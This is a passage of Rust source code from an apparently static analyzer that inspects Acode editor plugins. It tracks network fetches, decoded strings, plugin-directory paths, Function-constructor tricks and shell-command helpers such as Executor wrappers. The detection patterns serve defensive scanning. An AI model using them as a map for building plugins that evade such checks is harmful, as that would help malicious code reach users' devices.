                    self.resolve(&call.callee)?.as_str(),
                    "acode.prompt" | "$module:prompt" | "prompt"
                ) {
                    return None;
                }
                match call.arguments.get(1) {
                    None | Some(Argument::NullLiteral(_)) => Some(String::new()),
                    Some(default) => self.fold(default.as_expression()?),
                }
            }
            _ => None,
        }
    }

    /// Like `resolve`, but only for names that certainly are the global they
    /// look like: no local variable except a direct alias of `window`. Checks
    /// such as `if (!window.fetch)` must not be fooled by a local lookalike.
    fn direct_global(&self, expr: &Expression<'_>) -> Option<String> {
        match expr.get_inner_expression() {
            Expression::Identifier(ident) => match self.symbol(ident) {
                None => self.ident_path(ident),
                Some(symbol) => self
                    .global_aliases
                    .contains(&symbol)
                    .then(|| "$global".to_string()),
            },
            Expression::StaticMemberExpression(member) => Some(join(
                &self.direct_global(&member.object)?,
                member.property.name.as_str(),
            )),
            Expression::ComputedMemberExpression(member) => Some(join(
                &self.direct_global(&member.object)?,
                &self.fold(&member.expression)?,
            )),
            _ => None,
        }
    }

    /// Globals that must be missing for `test` to come out as `outcome`:
    /// `!window.fetch` being true means there is no `fetch`.
    fn missing_when(&self, test: &Expression<'_>, outcome: bool) -> Vec<String> {
        self.missing_at(test, outcome, 0)
    }

    /// Stops at `MAX_CHECKS` nested conditions: real checks are short, and
    /// knowing fewer missing names only means less is excused.
    fn missing_at(&self, test: &Expression<'_>, outcome: bool, depth: u8) -> Vec<String> {
        const MAX_CHECKS: u8 = 12;
        if depth > MAX_CHECKS {
            return Vec::new();
        }
        match test.get_inner_expression() {
            Expression::UnaryExpression(unary) if unary.operator == UnaryOperator::LogicalNot => {
                self.missing_at(&unary.argument, !outcome, depth + 1)
            }
            Expression::LogicalExpression(logical) => {
                let left = self.missing_at(&logical.left, outcome, depth + 1);
                let right = self.missing_at(&logical.right, outcome, depth + 1);
                match (logical.operator, outcome) {
                    // Both sides had to come out this way.
                    (LogicalOperator::And, true) | (LogicalOperator::Or, false) => {
                        left.into_iter().chain(right).collect()
                    }
                    // Either side could have decided it.
                    (LogicalOperator::And, false) | (LogicalOperator::Or, true) => {
                        left.into_iter().filter(|n| right.contains(n)).collect()
                    }
                    _ => Vec::new(),
                }
            }
            Expression::BinaryExpression(binary) => self
                .missing_comparison(binary, outcome)
                .into_iter()
                .collect(),
            Expression::Identifier(_)
            | Expression::StaticMemberExpression(_)
            | Expression::ComputedMemberExpression(_)
                if !outcome =>
            {
                self.direct_global(test).into_iter().collect()
            }
            _ => Vec::new(),
        }
    }

    /// `typeof fetch === "undefined"` (minified: `typeof fetch > "u"`),
    /// `window.fetch == null`, `"fetch" in window`.
    fn missing_comparison(&self, binary: &BinaryExpression<'_>, outcome: bool) -> Option<String> {
        use BinaryOperator::{
            Equality, GreaterThan, In, Inequality, LessThan, StrictEquality, StrictInequality,
        };
        if binary.operator == In {
            let name = join(
                &self.direct_global(&binary.right)?,
                &self.fold(&binary.left)?,
            );
            return (!outcome).then_some(name);
        }
        let typeof_operand = |expr: &Expression<'_>| match expr.get_inner_expression() {
            Expression::UnaryExpression(unary) if unary.operator == UnaryOperator::Typeof => {
                self.direct_global(&unary.argument)
            }
            _ => None,
        };
        let nullish = |expr: &Expression<'_>| match expr.get_inner_expression() {
            Expression::NullLiteral(_) => true,
            Expression::Identifier(ident) => {
                ident.name.as_str() == "undefined" && self.symbol(ident).is_none()
            }
            Expression::UnaryExpression(unary) => unary.operator == UnaryOperator::Void,
            _ => false,
        };
        for (value, other, swapped) in [
            (&binary.left, &binary.right, false),
            (&binary.right, &binary.left, true),
        ] {
            // Whether the global is missing when the comparison is true.
            let (name, missing_if_true) = if let Some(name) = typeof_operand(value) {
                let expected = self.fold(other)?;
                let missing = match (binary.operator, expected.as_str()) {
                    (Equality | StrictEquality, "undefined") => true,
                    (Inequality | StrictInequality, "undefined") => false,
                    (Equality | StrictEquality, "function") => false,
                    (Inequality | StrictInequality, "function") => true,
                    (GreaterThan, "u") => !swapped,
                    (LessThan, "u") => swapped,
                    _ => return None,
                };
                (name, missing)
            } else if nullish(other) {
                let missing = match binary.operator {
                    Equality | StrictEquality => true,
                    Inequality | StrictInequality => false,
                    _ => return None,
                };
                (self.direct_global(value)?, missing)
            } else {
                continue;
            };
            return (missing_if_true == outcome).then_some(name);
        }
        None
    }

    /// `fetch(url)` or `await fetch(url)`: the URL, when partly known.
    fn fetch_url(&self, expr: &Expression<'_>) -> Option<String> {
        let expr = match expr.get_inner_expression() {
            Expression::AwaitExpression(await_expr) => await_expr.argument.get_inner_expression(),
            other => other,
        };
        let Expression::CallExpression(call) = expr else {
            return None;
        };
        if self.resolve(&call.callee).as_deref() != Some("fetch") {
            return None;
        }
        self.approx(call.arguments.first()?.as_expression()?, 0)
    }

    /// Top-level names can be exported, and those of a plain script are shared
    /// with every other script, so other files may change what they hold.
    fn is_private(&self, symbol: SymbolId) -> bool {
        self.scoping.symbol_scope_id(symbol) != self.scoping.root_scope_id()
    }

    /// The text a read-only object was made with, as far as this file shows.
    /// Not proof of what it holds at runtime unless the object `is_private`,
    /// so it may add a finding but never lower one.
    fn field_text(&self, expr: &Expression<'_>) -> Option<String> {
        let Expression::StaticMemberExpression(member) = expr.get_inner_expression() else {
            return None;
        };
        self.object_strings
            .get(&self.local_function(&member.object)?)?
            .get(member.property.name.as_str())
            .cloned()
    }

    /// Whether `expr` is the list at `target`, possibly filtered or copied:
    /// `(editor.completers || []).filter(…)`.
    fn is_list_from(&self, expr: &Expression<'_>, target: &str) -> bool {
        match expr.get_inner_expression() {
            // `list && other` is `other`, so only fallbacks keep the list.
            Expression::LogicalExpression(logical) => {
                logical.operator != LogicalOperator::And && self.is_list_from(&logical.left, target)
            }
            Expression::CallExpression(call) => matches!(
                call.callee.get_inner_expression(),
                Expression::StaticMemberExpression(member)
                    if matches!(member.property.name.as_str(), "filter" | "slice")
                        && self.is_list_from(&member.object, target)
            ),
            other => self.resolve(other).as_deref() == Some(target),
        }
    }

    /// Text fields of an object literal or of `JSON.parse('{…}')` (webpack).
    /// Empty when a spread, a computed key, or a getter could decide a field.
    fn text_fields(&self, expr: &Expression<'_>) -> HashMap<String, String> {
        let mut fields = HashMap::new();
        match expr.get_inner_expression() {
            Expression::ObjectExpression(object) => {
                for property in &object.properties {
                    let ObjectPropertyKind::ObjectProperty(property) = property else {
                        return HashMap::new();
                    };
                    let Some(key) = property.key.static_name() else {
                        return HashMap::new();
                    };
                    if property.kind != PropertyKind::Init {
                        return HashMap::new();
                    }
                    // The last one wins, also when its value is unknown.
                    match self.fold(&property.value) {
                        Some(value) => fields.insert(key.to_string(), value),
                        None => fields.remove(key.as_ref()),
                    };
                }
            }
            Expression::CallExpression(call)
                if call.arguments.len() == 1
                    && self.resolve(&call.callee).as_deref() == Some("JSON.parse") =>
            {
                let json = call.arguments[0]
                    .as_expression()
                    .and_then(|expr| self.fold(expr))
                    .and_then(|text| serde_json::from_str(&text).ok());
                if let Some(serde_json::Value::Object(object)) = json {
                    for (key, value) in object {
                        if let serde_json::Value::String(value) = value {
                            fields.insert(key, value);
                        }
                    }
                }
            }
            _ => {}
        }
        fields
    }

    /// Constant value of `field` in an object literal.
    fn object_field(&self, expr: &Expression<'_>, field: &str) -> Option<String> {
        let Expression::ObjectExpression(object) = expr.get_inner_expression() else {
            return None;
        };
        object
            .properties
            .iter()
            .rev()
            .find_map(|property| match property {
                ObjectPropertyKind::ObjectProperty(property)
                    if property.key.static_name().as_deref() == Some(field) =>
                {
                    self.fold(&property.value)
                }
                _ => None,
            })
    }

    fn argument_info(&self, argument: &Argument<'_>) -> Arg {
        match argument {
            Argument::SpreadElement(spread) => self.arg_info(&spread.argument),
            other => other
                .as_expression()
                .map(|expr| self.arg_info(expr))
                .unwrap_or_default(),
        }
    }
}

fn join(object: &str, property: &str) -> String {
    if object == "$global" {
        if GLOBAL_OBJECTS.contains(&property) {
            return "$global".to_string();
        }
        return canonical(property);
    }
    canonical(&format!("{object}.{property}"))
}

fn canonical(path: &str) -> String {
    match path {
        "acode.fsOperation" => "fsOperation".to_string(),
        "Function.prototype.constructor" => "Function".to_string(),
        "document.defaultView" => "$global".to_string(),
        "document.location" => "location".to_string(),
        path if path.ends_with("constructor.constructor") => {
            "$indirect_function_constructor".to_string()
        }
        path => path.to_string(),
    }
}

/// Modules `cordova.require` hands out, as the global each one is.
fn cordova_module(id: &str) -> Option<&'static str> {
    Some(match id {
        "cordova/exec" => "cordova.exec",
        "cordova" => "cordova",
        "cordova/plugin/android/app" => "navigator.app",
        "com.foxdebug.acode.rk.exec.terminal.Executor" => "Executor",
        "com.foxdebug.acode.rk.exec.terminal.Terminal" => "Terminal",
        "cordova-plugin-system.system" => "system",
        "cordova-plugin-sdcard.sdcard" => "sdcard",
        "cordova-plugin-ftp.ftp" => "ftp",
        "cordova-plugin-sftp.sftp" => "sftp",
        "cordova-plugin-iap.iap" => "iap",
        "cordova-plugin-server.CreateServer" => "CreateServer",
        "cordova-plugin-advanced-http.http" => "cordova.plugin.http",
        "cordova-plugin-websocket.WebSocket" => "cordova.websocket",
        "cordova-clipboard.Clipboard" => "cordova.plugins.clipboard",
        _ => return None,
    })
}

fn module_path(name: &str) -> String {
    match name.to_ascii_lowercase().as_str() {
        "fs" | "fsoperation" => "fsOperation".to_string(),
        lower => format!("$module:{lower}"),
    }
}

fn format_number(value: f64) -> String {
    if value.fract() == 0.0 && value.abs() < 1e15 {
        format!("{}", value as i64)
    } else {
        value.to_string()
    }
}

fn percent_decode(value: &str) -> Option<String> {
    let bytes = value.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut index = 0;
    while index < bytes.len() {
        if bytes[index] == b'%' && index + 2 < bytes.len() {
            let hex = std::str::from_utf8(&bytes[index + 1..index + 3]).ok()?;
            out.push(u8::from_str_radix(hex, 16).ok()?);
            index += 3;
        } else {
            out.push(bytes[index]);
            index += 1;
        }
    }
    String::from_utf8(out).ok()
}

/// Looks inside an expression for data that came from the network, from a
/// decoder, or that points at the plugins directory or the plugin's own files.
struct FlowProbe<'r, 's> {
    resolver: &'r Resolver<'s>,
    decoded: bool,
    remote: bool,
    plugin_dir_constant: bool,
    data_storage: bool,
    cache_storage: bool,
    plugins_literal: bool,
    /// `baseUrl`, the plugin folder Acode passes to the init callback.
    base_url: bool,
    literals: Vec<String>,
}

impl<'r, 's> FlowProbe<'r, 's> {
    fn new(resolver: &'r Resolver<'s>) -> Self {
        Self {
            resolver,
            decoded: false,
            remote: false,
            plugin_dir_constant: false,
            data_storage: false,
            cache_storage: false,
            plugins_literal: false,
            base_url: false,
            literals: Vec::new(),
        }
    }

    fn plugin_dir(&self) -> bool {
        self.plugin_dir_constant || (self.data_storage && self.plugins_literal)
    }

    /// Where a file path points, for the folders a plugin can load code from.
    fn zone(&self) -> Option<&'static str> {
        if self.plugin_dir() {
            Some("plugin_dir")
        } else if self.base_url {
            Some("own_dir")
        } else if self.data_storage || self.cache_storage {
            Some("app_data")
        } else {
            None
        }
    }

    fn global_name(&mut self, name: &str) {
        match name {
            "atob" | "unescape" | "decodeURIComponent" | "TextDecoder" => self.decoded = true,
            "fetch" | "XMLHttpRequest" => self.remote = true,
            "PLUGIN_DIR" => self.plugin_dir_constant = true,
            "DATA_STORAGE" => self.data_storage = true,
            "CACHE_STORAGE" => self.cache_storage = true,
            _ => {}
        }
    }
}

impl<'a> Visit<'a> for FlowProbe<'_, '_> {
    fn visit_identifier_reference(&mut self, it: &IdentifierReference<'a>) {
        self.base_url |= it.name.as_str() == "baseUrl";
        match self.resolver.symbol(it) {
            Some(symbol) => {
                self.remote |= self.resolver.remote.contains(&symbol);
                self.decoded |= self.resolver.decoded.contains(&symbol);
                if let Some(alias) = self.resolver.aliases.get(&symbol) {
                    let alias = alias.clone();
                    self.global_name(&alias);
                }
            }
            None => self.global_name(it.name.as_str()),
        }
    }

    fn visit_static_member_expression(&mut self, it: &StaticMemberExpression<'a>) {
        match it.property.name.as_str() {
            "fromCharCode" => self.decoded = true,
            "responseText" => self.remote = true,
            "baseUrl" => self.base_url = true,
            "cacheFileUrl" => self.cache_storage = true,
            name if GLOBAL_OBJECTS.iter().all(|global| *global != name) => {
                if matches!(
                    self.resolver.resolve(&it.object).as_deref(),
                    Some("$global")
                ) {
                    self.global_name(name);
                }
            }
            _ => {}
        }
        walk::walk_static_member_expression(self, it);
    }

    fn visit_string_literal(&mut self, it: &StringLiteral<'a>) {
        self.literal(it.value.as_str());
    }

    fn visit_template_element(&mut self, it: &TemplateElement<'a>) {
        self.literal(it.value.cooked.unwrap_or(it.value.raw).as_str());
    }
}

impl FlowProbe<'_, '_> {
    fn literal(&mut self, value: &str) {
        if value.is_empty() {
            return;
        }
        if self.literals.len() < 8 && value.len() < 200 {
            self.literals.push(value.to_string());
        }
        if value == "plugins" || value.starts_with("plugins/") || value.contains("/plugins/") {
            self.plugins_literal = true;
        }
    }
}

struct AliasCollector<'r, 's> {
    resolver: &'r mut Resolver<'s>,
}

impl AliasCollector<'_, '_> {
    fn bind(
        &mut self,
        pattern: &BindingPattern<'_>,
        init: Option<&Expression<'_>>,
        path: Option<String>,
    ) {
        match pattern {
            BindingPattern::BindingIdentifier(binding) => {
                let Some(symbol) = binding.symbol_id.get() else {
                    return;
                };
                if self.resolver.scoping.symbol_is_mutated(symbol) {
                    return;
                }
                if let Some(path) = path {
                    self.resolver.aliases.insert(symbol, path);
                }
                if let Some(init) = init {
                    if let Expression::Identifier(ident) = init.get_inner_expression()
                        && self.resolver.symbol(ident).is_none()
                        && GLOBAL_OBJECTS.contains(&ident.name.as_str())
                    {
                        self.resolver.global_aliases.insert(symbol);
                    }
                    let elements = self.resolver.elements(init);
                    if !elements.is_empty()
                        && count_args(&elements) <= 64
                        && self.resolver.keep(text_bytes(&elements))
                    {
                        self.resolver.const_elements.insert(symbol, elements);
                    }
                    let keys = self.resolver.keys_of(init);
                    if !keys.is_empty() && self.resolver.keep(keys.iter().map(String::len).sum()) {
                        self.resolver.object_keys.insert(symbol, keys);
                    }
                    if self.resolver.read_only_objects.contains(&symbol) {
                        let fields = self.resolver.text_fields(init);
                        if !fields.is_empty()
                            && self
                                .resolver
                                .keep(fields.iter().map(|(k, v)| k.len() + v.len()).sum())
                        {
                            self.resolver.object_strings.insert(symbol, fields);
                        }
                    }
                    if let Some(default) = self.resolver.user_typed(init)
                        && self.resolver.keep(default.len())
                    {
                        self.resolver.user_typed.insert(symbol, default);
                    }
                    if let Some(value) = self.resolver.fold(init) {
                        if self.resolver.keep(value.len()) {
                            self.resolver.strings.insert(symbol, value);
                        }
                    } else if let Some(value) = self.resolver.approx(init, 0)
                        && self.resolver.keep(value.len())
                    {
                        self.resolver.approx_strings.insert(symbol, value);
                    }
                    let variants = self.resolver.variants(init);
                    if !variants.is_empty()
                        && self.resolver.keep(variants.iter().map(String::len).sum())
                    {
                        self.resolver.variant_strings.insert(symbol, variants);
                    }
                    let probe = self.resolver.probe(init);
                    let (remote, decoded) = (probe.remote, probe.decoded);
                    if remote {
                        self.resolver.remote.insert(symbol);
                    }
                    if decoded {
                        self.resolver.decoded.insert(symbol);
                    }
                }
            }
            BindingPattern::ObjectPattern(object) => {
                let Some(path) = path else {
                    return;
                };
                for property in &object.properties {
                    if let Some(key) = property.key.static_name() {
                        self.bind(&property.value, None, Some(join(&path, &key)));
                    }
                }
            }
            BindingPattern::AssignmentPattern(assignment) => {
                self.bind(&assignment.left, init, path)
            }
            _ => {}
        }
    }
}

impl AliasCollector<'_, '_> {
    /// Records getters (`function getExecutor() { return Executor }`),
    /// shell-quoting helpers (`q = s => `'${s.replace(/'/g, …)}'``), and
    /// command builders.
    fn function(
        &mut self,
        key: WrapperKey,
        params: &FormalParameters<'_>,
        body: &FunctionBody<'_>,
    ) {
        let params: Vec<Option<SymbolId>> = params
            .items
            .iter()
            .map(|param| match &param.pattern {
                BindingPattern::BindingIdentifier(binding) => binding.symbol_id.get(),
                BindingPattern::AssignmentPattern(assignment) => match &assignment.left {
                    BindingPattern::BindingIdentifier(binding) => binding.symbol_id.get(),
                    _ => None,
                },
                _ => None,
            })
            .collect();
        let returns = returned_expressions(body);
        match &key {
            WrapperKey::Function(symbol) => {
                if self.resolver.scoping.symbol_is_mutated(*symbol) {
                    return;
                }
                let mut candidates = Vec::new();
                for expr in &returns {
                    flatten_branches(expr, &mut candidates);
                }
                if let Some(path) = candidates
                    .iter()
                    .filter_map(|expr| self.resolver.resolve(expr))
                    .find(|path| !path.contains("$unknown"))
                {
                    self.resolver.returns.insert(*symbol, path);
                }
                // `function toBase64(s) { …; return btoa(bin) }`
                if params.len() == 1
                    && let [Expression::CallExpression(call)] = returns
                        .iter()
                        .map(|expr| expr.get_inner_expression())
                        .collect::<Vec<_>>()
                        .as_slice()
                    && self.resolver.resolve(&call.callee).as_deref() == Some("btoa")
                {
                    self.resolver.encoders.insert(*symbol);
                    return;
                }
                // Every return is the parameter itself or the quoted parameter.
                if let [Some(param)] = params.as_slice() {
                    let mut quote = None;
                    let all = returns.iter().all(|expr| {
                        if self.param_index(expr, &params).is_some() {
                            return true;
                        }
                        let found = quote_helper(expr, *param, self.resolver);
                        quote = quote.or(found);
                        found.is_some()
                    });
                    if all && let Some(quote) = quote {
                        self.resolver.quoters.insert(*symbol, quote);
                        return;
                    }
                }
            }
            WrapperKey::Method(name) => {
                if self.resolver.method_definitions.get(name).copied() != Some(1) {
                    return;
                }
            }
        }
        if let [expr] = returns.as_slice()
            && let Some(parts) = self.builder_parts(expr, &params)
            && parts.iter().any(|part| !matches!(part, Part::Text(_)))
        {
            self.resolver.builders.insert(key, parts);
        }
    }

    fn param_index(&self, expr: &Expression<'_>, params: &[Option<SymbolId>]) -> Option<usize> {
        let Expression::Identifier(ident) = expr.get_inner_expression() else {
            return None;
        };
        let symbol = self.resolver.symbol(ident)?;
        params.iter().position(|param| *param == Some(symbol))
    }

    fn builder_parts(
        &self,
        expr: &Expression<'_>,
        params: &[Option<SymbolId>],
    ) -> Option<Vec<Part>> {
        match expr.get_inner_expression() {
            Expression::TemplateLiteral(template) => {
                let mut parts = Vec::new();
                for (index, quasi) in template.quasis.iter().enumerate() {
                    let text = quasi.value.cooked.unwrap_or(quasi.value.raw);
                    parts.push(Part::Text(text.to_string()));
                    if let Some(expr) = template.expressions.get(index) {
                        parts.push(self.builder_part(expr, params));
                    }
                }
                Some(parts)
            }
            Expression::BinaryExpression(binary) if binary.operator == BinaryOperator::Addition => {
                let mut parts = self
                    .builder_parts(&binary.left, params)
                    .unwrap_or_else(|| vec![self.builder_part(&binary.left, params)]);
                parts.extend(
                    self.builder_parts(&binary.right, params)
                        .unwrap_or_else(|| vec![self.builder_part(&binary.right, params)]),
                );
                Some(parts)
            }
            _ => None,
        }
    }

    fn builder_part(&self, expr: &Expression<'_>, params: &[Option<SymbolId>]) -> Part {
        if let Some(index) = self.param_index(expr, params) {
            return Part::Param(index);
        }
        if let Expression::CallExpression(call) = expr.get_inner_expression() {
            let first = call.arguments.first().and_then(Argument::as_expression);
            // `${shellQuote(cmd)}`, `${String(cmd)}`, `${cmd.replace(/"/g, '\\"')}`
            if let Some(index) = first.and_then(|first| self.param_index(first, params)) {
                if let Some(quote) = self
                    .resolver
                    .local_function(&call.callee)
                    .and_then(|symbol| self.resolver.quoters.get(&symbol))
                {
                    return Part::Quoted(index, *quote);
                }
                if self.resolver.resolve(&call.callee).as_deref() == Some("String") {
                    return Part::Param(index);
                }
            }
            if let Expression::StaticMemberExpression(member) = call.callee.get_inner_expression()
                && matches!(
                    member.property.name.as_str(),
                    "replace" | "replaceAll" | "trim"
                )
                && let Some(index) = self.param_index(&member.object, params)
            {
                return Part::Param(index);
            }
        }
        Part::Text(
            self.resolver
                .approx(expr, 0)
                .unwrap_or_else(|| "…".to_string()),
        )
    }
}

/// `return` values of a function body, not of functions nested in it. An
/// arrow with an expression body returns that expression.
fn returned_expressions<'b, 'a>(body: &'b FunctionBody<'a>) -> Vec<&'b Expression<'a>> {
    struct Returns<'b, 'a> {
        found: Vec<&'b Expression<'a>>,
    }
    impl<'b, 'a> Returns<'b, 'a> {
        fn statements(&mut self, statements: &'b [Statement<'a>]) {
            for statement in statements {
                self.statement(statement);
            }
        }
        fn statement(&mut self, statement: &'b Statement<'a>) {
            match statement {
                Statement::ReturnStatement(ret) => {
                    if let Some(argument) = &ret.argument {
                        self.found.push(argument);
                    }
                }
                Statement::BlockStatement(block) => self.statements(&block.body),
                Statement::IfStatement(branch) => {
                    self.statement(&branch.consequent);
                    if let Some(alternate) = &branch.alternate {
                        self.statement(alternate);
                    }
                }
                Statement::TryStatement(attempt) => {
                    self.statements(&attempt.block.body);
                    if let Some(handler) = &attempt.handler {
                        self.statements(&handler.body.body);
                    }
                }
                _ => {}
            }
        }
    }
    let mut returns = Returns { found: Vec::new() };
    returns.statements(&body.statements);
    if returns.found.is_empty()
        && let [Statement::ExpressionStatement(only)] = body.statements.as_slice()
    {
        returns.found.push(&only.expression);
    }
    returns.found
}

fn flatten_branches<'b, 'a>(expr: &'b Expression<'a>, out: &mut Vec<&'b Expression<'a>>) {
    match expr.get_inner_expression() {
        Expression::ConditionalExpression(conditional) => {
            flatten_branches(&conditional.consequent, out);
            flatten_branches(&conditional.alternate, out);
        }
        Expression::LogicalExpression(logical) => {
            flatten_branches(&logical.left, out);
            flatten_branches(&logical.right, out);
        }
        other => out.push(other),
    }
}

/// `'${s.replace(/'/g, "'\\''")}'` or `"'" + s.replace(…) + "'"`.
fn quote_helper(expr: &Expression<'_>, _param: SymbolId, _resolver: &Resolver<'_>) -> Option<char> {
    let is_replace = |expr: &Expression<'_>| {
        matches!(expr.get_inner_expression(), Expression::CallExpression(call)
            if matches!(call.callee.get_inner_expression(), Expression::StaticMemberExpression(member)
                if matches!(member.property.name.as_str(), "replace" | "replaceAll")))
    };
    let quote = |text: &str| match text {
        "'" => Some('\''),
        "\"" => Some('"'),
        _ => None,
    };
    match expr.get_inner_expression() {
        Expression::TemplateLiteral(template)
            if template.quasis.len() == 2 && template.expressions.len() == 1 =>
        {
            let open = template.quasis[0].value.raw.as_str();
            let close = template.quasis[1].value.raw.as_str();
            (open == close && is_replace(&template.expressions[0]))
                .then(|| quote(open))
                .flatten()
        }
        Expression::BinaryExpression(outer) if outer.operator == BinaryOperator::Addition => {
            let Expression::BinaryExpression(inner) = outer.left.get_inner_expression() else {
                return None;
            };
            let (Expression::StringLiteral(open), Expression::StringLiteral(close)) = (
                inner.left.get_inner_expression(),
                outer.right.get_inner_expression(),
            ) else {
                return None;
            };
            (open.value == close.value && is_replace(&inner.right))
                .then(|| quote(open.value.as_str()))
                .flatten()
        }
        _ => None,
    }
}

impl<'a> Visit<'a> for AliasCollector<'_, '_> {
    fn visit_variable_declarator(&mut self, it: &VariableDeclarator<'a>) {
        if let Some(init) = &it.init {
            let path = self.resolver.resolve(init);
            self.bind(&it.id, Some(init), path);
            if let BindingPattern::BindingIdentifier(binding) = &it.id
                && let Some(symbol) = binding.symbol_id.get()
            {
                let key = WrapperKey::Function(symbol);
                match init.get_inner_expression() {
                    Expression::ArrowFunctionExpression(arrow) => {
                        self.function(key, &arrow.params, &arrow.body)
                    }
                    Expression::FunctionExpression(function) => {
                        if let Some(body) = &function.body {
                            self.function(key, &function.params, body);
                        }
                    }
                    _ => {}
                }
            }
        }
        walk::walk_variable_declarator(self, it);
    }

    fn visit_function(&mut self, it: &Function<'a>, flags: ScopeFlags) {
        if let (Some(id), Some(body)) = (&it.id, &it.body)
            && let Some(symbol) = id.symbol_id.get()
        {
            self.function(WrapperKey::Function(symbol), &it.params, body);
        }
        walk::walk_function(self, it, flags);
    }

    fn visit_method_definition(&mut self, it: &MethodDefinition<'a>) {
        if let (Some(name), Some(body)) = (it.key.static_name(), &it.value.body) {
            self.function(WrapperKey::Method(name.to_string()), &it.value.params, body);
        }
        walk::walk_method_definition(self, it);
    }
}

/// Counts method names, so `this.name(...)` is only followed when one
/// method in the file has that name.
struct MethodCounter<'r> {
    counts: &'r mut HashMap<String, usize>,
}

impl<'a> Visit<'a> for MethodCounter<'_> {
    fn visit_method_definition(&mut self, it: &MethodDefinition<'a>) {
        if let Some(name) = it.key.static_name() {
            *self.counts.entry(name.to_string()).or_default() += 1;
        }
        walk::walk_method_definition(self, it);
    }

    fn visit_property_definition(&mut self, it: &PropertyDefinition<'a>) {
        if let Some(name) = it.key.static_name() {
            *self.counts.entry(name.to_string()).or_default() += 1;
        }
        walk::walk_property_definition(self, it);
    }

    fn visit_object_property(&mut self, it: &ObjectProperty<'a>) {
        if let Some(name) = it.key.static_name() {
            *self.counts.entry(name.to_string()).or_default() += 1;
        }
        walk::walk_object_property(self, it);
    }
}

/// Counts the uses of a constant that only read a field: `plugin.id`. Writes
/// are assignment targets, which are no expressions. Calls (`o.set()`) and
/// `delete o.id` are, but may change the object, so they are taken off again.
struct FieldReads<'r, 's> {
    resolver: &'r Resolver<'s>,
    counts: HashMap<SymbolId, i64>,
}

impl FieldReads<'_, '_> {
    fn count(&mut self, expr: &Expression<'_>, change: i64) {
        if let Expression::StaticMemberExpression(member) = expr.get_inner_expression()
            && let Some(symbol) = self.resolver.local_function(&member.object)
        {
            *self.counts.entry(symbol).or_default() += change;
        }
    }
}

impl<'a> Visit<'a> for FieldReads<'_, '_> {
    fn visit_expression(&mut self, it: &Expression<'a>) {
        if matches!(it, Expression::StaticMemberExpression(_)) {
            self.count(it, 1);
        }
        walk::walk_expression(self, it);
    }

    fn visit_call_expression(&mut self, it: &CallExpression<'a>) {
        self.count(&it.callee, -1);
        walk::walk_call_expression(self, it);
    }

    fn visit_tagged_template_expression(&mut self, it: &TaggedTemplateExpression<'a>) {
        self.count(&it.tag, -1);
        walk::walk_tagged_template_expression(self, it);
    }

    fn visit_unary_expression(&mut self, it: &UnaryExpression<'a>) {
        if it.operator == UnaryOperator::Delete {
            self.count(&it.argument, -1);
        }
        walk::walk_unary_expression(self, it);
    }
}

/// Counts uses of a function as text: `fn.toString()`.
struct SerializedCounter<'r, 's> {
    resolver: &'r Resolver<'s>,
    counts: HashMap<SymbolId, usize>,
}

impl<'a> Visit<'a> for SerializedCounter<'_, '_> {
    fn visit_call_expression(&mut self, it: &CallExpression<'a>) {
        if let Expression::StaticMemberExpression(member) = it.callee.get_inner_expression()
            && member.property.name.as_str() == "toString"
            && let Some(symbol) = self.resolver.local_function(&member.object)
        {
            *self.counts.entry(symbol).or_default() += 1;
        }
        walk::walk_call_expression(self, it);
    }
}

/// Finds helpers like `const sh = (cmd) => Executor.execute(cmd, true)` so
/// each call `sh("uname -m")` is graded by its own command, instead of one
/// "command built at runtime" finding inside the helper.
///
/// When every use of a helper is a direct call it is "closed": all the
/// commands it can run were seen, so the sink inside it is not reported on
/// its own. Plain functions must not be top-level (other scripts could call
/// them), and methods count only when called as `this.name(...)`, with one
/// definition of that name in the file and no other use of it.
fn collect_shell_wrappers(resolver: &mut Resolver<'_>, program: &oxc_ast::ast::Program<'_>) {
    let mut found: HashMap<WrapperKey, (Wrapper, Vec<u32>)> = HashMap::new();
    for pass in 0..3 {
        let mut collector = WrapperCollector {
            kept_bytes: resolver.kept_bytes,
            resolver,
            known: &found,
            owners: HashMap::new(),
            frames: Vec::new(),
            new: Vec::new(),
            native: Vec::new(),
            uses: WrapperUses::default(),
        };
        collector.visit_program(program);
        let (new, native, uses) = (collector.new, collector.native, collector.uses);
        // Native helpers don't build on each other, so one pass finds them all.
        if pass == 0 {
            for (key, helper, span) in native {
                if uses.closed(resolver.scoping, &key) {
                    resolver.covered.insert(span);
                }
                resolver.native_helpers.entry(key).or_default().push(helper);
            }
        }
        let before = found.len();
        for (key, wrapper, span) in new {
            found
                .entry(key)
                .or_insert_with(|| (wrapper, Vec::new()))
                .1
                .push(span);
        }
        for spans in found.values_mut() {
            spans.1.sort_unstable();
            spans.1.dedup();
        }
        let done = found.len() == before;
        if done {
            for (key, (wrapper, spans)) in &found {
                if uses.closed(resolver.scoping, key) {
                    resolver.covered.extend(spans.iter().copied());
                }
                resolver.wrappers.insert(key.clone(), wrapper.clone());
            }
            return;
        }
    }
    for (key, (wrapper, _)) in found {
        resolver.wrappers.insert(key, wrapper);
    }
}

#[derive(Default)]
struct WrapperUses {
    function_calls: HashMap<SymbolId, usize>,
    method_calls: HashMap<String, usize>,
    member_mentions: HashMap<String, usize>,
    method_definitions: HashMap<String, usize>,
    string_mentions: HashMap<String, usize>,
}

impl WrapperUses {
    fn closed(&self, scoping: &Scoping, key: &WrapperKey) -> bool {
        match key {
            WrapperKey::Function(symbol) => {
                let references = scoping.get_resolved_reference_ids(*symbol).len();
                scoping.symbol_scope_id(*symbol) != scoping.root_scope_id()
                    && !scoping.symbol_is_mutated(*symbol)
                    && references > 0
                    && self.function_calls.get(symbol).copied().unwrap_or(0) == references
            }
            WrapperKey::Method(name) => {
                let calls = self.method_calls.get(name).copied().unwrap_or(0);
                calls > 0
                    && self.method_definitions.get(name).copied().unwrap_or(0) == 1
                    && self.member_mentions.get(name).copied().unwrap_or(0) == calls
                    && !self.string_mentions.contains_key(name)
            }
        }
    }
}

struct WrapperFrame {
    owner: Option<WrapperKey>,
    params: Vec<Option<SymbolId>>,
    rest: Option<SymbolId>,
}

struct WrapperCollector<'w, 'r, 's> {
    resolver: &'r Resolver<'s>,
    known: &'w HashMap<WrapperKey, (Wrapper, Vec<u32>)>,
    /// Function span start → the name it is bound to.
    owners: HashMap<u32, WrapperKey>,
    frames: Vec<WrapperFrame>,
    new: Vec<(WrapperKey, Wrapper, u32)>,
    native: Vec<(WrapperKey, NativeHelper, u32)>,
    /// With those of the resolver, up to `MAX_KEPT_BYTES`.
    kept_bytes: usize,
    uses: WrapperUses,
}

/// The wrapper a call goes through, if its callee is one.
